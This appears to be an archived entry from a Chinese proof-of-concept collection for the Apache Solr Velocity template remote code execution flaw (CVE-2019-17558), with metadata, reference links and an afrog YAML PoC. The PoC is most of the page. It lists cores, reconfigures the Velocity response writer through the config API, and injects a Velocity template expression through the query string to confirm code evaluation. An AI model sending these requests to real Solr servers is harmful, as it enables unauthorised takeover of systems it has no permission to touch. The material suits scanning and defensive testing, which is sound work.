---
title: 'solr-velocity-template-rce: solr velocity template rce'
cve: ''
severity: 高危
type: ''
vendor: apache
product: solr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-velocity-template-rce.yaml
biupoc_url: https://poc.biu.life/ti/gerRsi7BLCMV0MwhHzvZQL16TJF3sVPrBZXn98wqdjH0wrHNYhkKkJ3Y-5qUKjYb_gaQPMmTS5NWB5b4mW9g
references:
- https://www.rapid7.com/db/modules/exploit/multi/http/solr_velocity_rce/
- https://github.com/AleWong/Apache-Solr-RCE-via-Velocity-template
- https://www.exploit-db.com/exploits/48338
- https://nvd.nist.gov/vuln/detail/CVE-2019-17558
- https://www.tenable.com/plugins/nessus/131734
- https://blog.scrt.ch/2023/05/01/solr-rce-from-exposed-administration-interface/
- https://hackerone.com/reports/822002
- https://nsfocusglobal.com/apache-solr-velocity-remote-code-execution-vulnerability-handling-guide/
- https://www.exploit-db.com/exploits/47572
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/multi/http/solr_velocity_rce.rb
---

# solr-velocity-template-rce: solr velocity template rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gerRsi7BLCMV0MwhHzvZQL16TJF3sVPrBZXn98wqdjH0wrHNYhkKkJ3Y-5qUKjYb_gaQPMmTS5NWB5b4mW9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：solr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

solr velocity template rce

## PoC

```yaml
id: solr-velocity-template-rce

info:
  name: solr velocity template rce
  author: daffainfo
  severity: critical
  description: solr velocity template rce
  reference:
    - https://gist.githubusercontent.com/s00py/a1ba36a3689fa13759ff910e179fc133/raw/fae5e663ffac0e3996fd9dbb89438310719d347a/gistfile1.txt
    - https://cert.360.cn/warning/detail?id=fba518d5fc5c4ed4ebedff1dab24caf2

set:
    r1: randomInt(20000, 40000)
    r2: randomInt(20000, 40000)
rules:
    r0:
        request:
            method: GET
            path: /solr/admin/cores?wt=json
            follow_redirects: false
        expression: response.status == 200 && response.body.bcontains(b"responseHeader")
        output:
            search: '"\"name\":\"(?P<core>[^\"]+)\"".bsubmatch(response.body)'
            core: search["core"]
    r1:
        request:
            method: POST
            path: /solr/{{core}}/config
            headers:
                Content-Type: application/json
            body: |-
                {
                  "update-queryresponsewriter": {
                    "startup": "test",
                    "name": "velocity",
                    "class": "solr.VelocityResponseWriter",
                    "template.base.dir": "",
                    "solr.resource.loader.enabled": "true",
                    "params.resource.loader.enabled": "true"
                  }
                }
        expression: response.status == 200
    r2:
        request:
            method: GET
            path: /solr/{{core}}/select?q=1&&wt=velocity&v.template=custom&v.template.custom=%23set(%24c%3D{{r1}}%20*%20{{r2}})%24c
            follow_redirects: false
        expression: response.body.bcontains(bytes(string(r1 * r2)))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_solr-velocity-template-rce-solr-velocity-template-rce.yaml`](../../pocs/2025/2025_solr-velocity-template-rce-solr-velocity-template-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-velocity-template-rce.yaml
- https://www.rapid7.com/db/modules/exploit/multi/http/solr_velocity_rce/
- https://github.com/AleWong/Apache-Solr-RCE-via-Velocity-template
- https://www.exploit-db.com/exploits/48338
- https://nvd.nist.gov/vuln/detail/CVE-2019-17558
- https://www.tenable.com/plugins/nessus/131734
- https://blog.scrt.ch/2023/05/01/solr-rce-from-exposed-administration-interface/
- https://hackerone.com/reports/822002
- https://nsfocusglobal.com/apache-solr-velocity-remote-code-execution-vulnerability-handling-guide/
- https://www.exploit-db.com/exploits/47572
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/multi/http/solr_velocity_rce.rb
